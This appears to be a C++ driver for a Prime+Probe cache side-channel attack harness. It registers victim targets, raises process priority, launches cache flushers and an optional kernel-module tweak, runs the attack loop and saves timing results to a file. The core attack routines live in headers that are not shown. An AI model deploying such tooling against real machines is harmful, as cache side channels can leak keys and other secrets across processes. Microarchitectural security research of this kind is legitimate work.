
extern "C"{
    #include "fast_attack/main.h"
    void *get_uncached_mem( size_t size);
    void last_opti(void);;
    void start_attack_signal(void);
    void end_attack_signal(void);
    void czoom_launch(void);
    void czoom_stop(void);
}
#include <vector>
#include <array>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include "stdio.h"
#include "file_out.hh"
#include "attack/main.hh"
#define RES_SIZE 20000000ul //800000
#define ABNORMAL 30000




PpCacheDescr_t* get_caches_struct();
PpResult_t* res;
void exit_run(int val);



void full_attack_wait_loop(PpFullResult_t* res_array,size_t res_size,bool volatile* signal_start){
    printf("attack inited. waiting for signal while refreshing TLB, res[%li]\n",res_size);
    size_t i=0;bool looped_once=false;
    while(!*signal_start){
        res_array[i].time_length=0xdeadbeef;
        i+=(0x1000)/sizeof(res_array[i]);
        if(i>=res_size){
            if(!looped_once)printf("looping around RES TLB refresh\n");
            looped_once=true;
            i=0;
        }
    }
}


void launch_angry_flusher(void);
void close_angry_flusher(void);

template<typename res_t>
size_t result_to_string( res_t* res_it,size_t j,char* buffer,size_t len);

template<>
size_t result_to_string<PpFullResult_t>(PpFullResult_t* res_it,size_t j,
char* buffer,size_t len){
    size_t count;
    PpPrime_t** arr=get_prime_array(&count);
    size_t vic_i=j%count;
    size_t id=arr[vic_i]->phy_addr;
    return PpFullResult_to_string(res_it,id,j,buffer,len);
}


__attribute_noinline__ void output_message_function(size_t last_i){
    printf("attack_output:%li\n",last_i);
}

template<typename res_t>
void output_function(res_t* res_array,size_t last_i,bool chained_array){
    char buffer[1024];
    output_message_function(last_i);
    res_t* res_it;
    res_it=&res_array[0];
    size_t i=0;
    BaseFileOutput& out_file=BaseFileOutput::get_file("output.res");

    while(i<last_i){
        size_t len=result_to_string<res_t>(res_it,i,buffer,1024);
        out_file.push(buffer,len);
        i++;
        res_it=&res_array[i];
        if(i%1000==0){
            printf("batch:%li/%li\n",i,last_i);
        }
  }
  out_file.close();
}
void attack_loop_start();
inline void attack_loop_start(){
    asm volatile("nop");
    asm volatile("nop");
    return;
}


template <typename result_t>
result_t* allocate_result(size_t size){
    if(RES_UNCACHED){
        return (result_t*)get_uncached_mem(size*sizeof(result_t));
    }else{
        return (result_t*)malloc(size*sizeof(result_t));
    }
}
int main_attack(std::vector<std::string> victim_list,size_t res_size,
    bool volatile* signal_start, bool volatile* signal_stop){
   PpInfo_probe();
  size_t last_i=0;PpCacheDescr_t* caches;
   if(victim_list.size()==0){
    printf("NO victim provided:\n");
    exit_run(1);
  }
  caches=get_caches_struct();
  init_attack(caches);
  
  std::vector<const char*>victim_cstr_list;
  for(auto& c:victim_list){
    victim_cstr_list.push_back(c.c_str());
  }

  init_attack_victim(victim_cstr_list.data(),victim_cstr_list.size());
  system("cat /proc/interrupts");
  res_size=(res_size>0)?std::min(RES_SIZE,res_size):RES_SIZE;
  PpFullResult_t* farray=allocate_result<PpFullResult_t>(res_size);
  if(!*signal_start)full_attack_wait_loop(farray,res_size,signal_start);

  
  start_attack_signal();

  //enabling LINUX special opti
  increase_priority();
  if(ATTACK_MOD_EN.size()>0)
      attack_opti_mod(ATTACK_MOD_EN.c_str());
  launch_angry_flusher();
  czoom_launch();
  //disable if not needed

    //flush_all_caches();  
    //last_opti();


  last_i=full_attack_loop(farray,res_size,REVERSE,ALWAYS_PRIME,(bool*)signal_stop);

  czoom_stop();
  close_angry_flusher();
  if(ATTACK_MOD_EN.size()>0)
      attack_opti_mod("0");
  end_attack_signal();
  restore_priority();
  system("cat /proc/interrupts");
  //outputing data
  output_function(farray,last_i,false);
  
  exit_run(0);
  return 0;
}
